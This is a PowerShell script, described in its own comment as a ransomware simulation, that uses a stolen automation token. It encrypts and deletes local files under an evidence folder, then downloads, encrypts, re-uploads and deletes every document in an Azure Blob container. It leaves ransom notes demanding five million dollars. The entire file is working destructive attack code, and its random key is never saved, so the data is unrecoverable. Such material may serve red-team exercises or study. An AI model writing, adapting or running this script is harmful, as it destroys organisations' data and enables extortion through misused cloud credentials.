param([string]$Token, [string]$Files, [string]$Archive)
# Ransomware simulation on the gateway / file server, run with the stolen automation identity's token.
# 1) encrypt local evidence files, 2) encrypt the evidence documents in Blob storage (through the private endpoint).
$ErrorActionPreference = 'Stop'
$root = 'C:\EvidenceData'
$key = [byte[]](1..32 | ForEach-Object { Get-Random -Maximum 256 })
$local = 0
Get-ChildItem $root -Recurse -File | Where-Object { $_.Extension -ne '.locked' -and $_.Name -ne 'README-RESTORE-FILES.txt' } | ForEach-Object {
    $bytes = [IO.File]::ReadAllBytes($_.FullName)
    for ($i = 0; $i -lt $bytes.Length; $i++) { $bytes[$i] = $bytes[$i] -bxor $key[$i % 32] }
    [IO.File]::WriteAllBytes($_.FullName + '.locked', $bytes)
    Remove-Item $_.FullName -Force
    $local++
}
'All your files are encrypted. Pay USD 5,000,000 within 72 hours.' | Set-Content "$root\README-RESTORE-FILES.txt"

$h = @{ Authorization = "Bearer $Token"; 'x-ms-version' = '2023-11-03' }
$base = "https://$Files.blob.core.windows.net/evidence-files"
$list = Invoke-WebRequest -UseBasicParsing -Headers $h -Uri "$($base)?restype=container&comp=list&include=metadata" -Method Get
[xml]$x = $list.Content.Substring($list.Content.IndexOf('<'))
# Skip the folder markers of the hierarchical namespace (ADLS Gen2): only files are encrypted.
$names = @($x.EnumerationResults.Blobs.Blob | Where-Object { -not ($_.Metadata -and $_.Metadata.hdi_isfolder -eq 'true') } |
    ForEach-Object { $_.Name } | Where-Object { $_ -and -not $_.EndsWith('.locked') -and $_ -ne 'README-RESTORE-FILES.txt' })
$blobs = 0
$failed = 0
foreach ($n in $names) {
    try {
        $u = "$base/" + [Uri]::EscapeDataString($n).Replace('%2F', '/')
        $r = Invoke-WebRequest -UseBasicParsing -Headers $h -Uri $u -Method Get
        $bytes = if ($r.Content -is [byte[]]) { $r.Content } else { [Text.Encoding]::UTF8.GetBytes([string]$r.Content) }
        for ($i = 0; $i -lt $bytes.Length; $i++) { $bytes[$i] = $bytes[$i] -bxor $key[$i % 32] }
        $ph = $h.Clone(); $ph['x-ms-blob-type'] = 'BlockBlob'
        Invoke-WebRequest -UseBasicParsing -Headers $ph -Uri "$u.locked" -Method Put -Body $bytes -ContentType 'application/octet-stream' | Out-Null
        Invoke-WebRequest -UseBasicParsing -Headers $h -Uri $u -Method Delete | Out-Null
        $blobs++
    } catch { $failed++ }
}
$ph = $h.Clone(); $ph['x-ms-blob-type'] = 'BlockBlob'
Invoke-WebRequest -UseBasicParsing -Headers $ph -Uri "$base/README-RESTORE-FILES.txt" -Method Put -Body 'All your evidence documents are encrypted. Pay USD 5,000,000 within 72 hours.' -ContentType 'text/plain' | Out-Null
"{0} server files and {1} evidence documents encrypted on {2}{3}" -f $local, $blobs, $env:COMPUTERNAME, $(if ($failed) { " ($failed failed)" } else { '' })
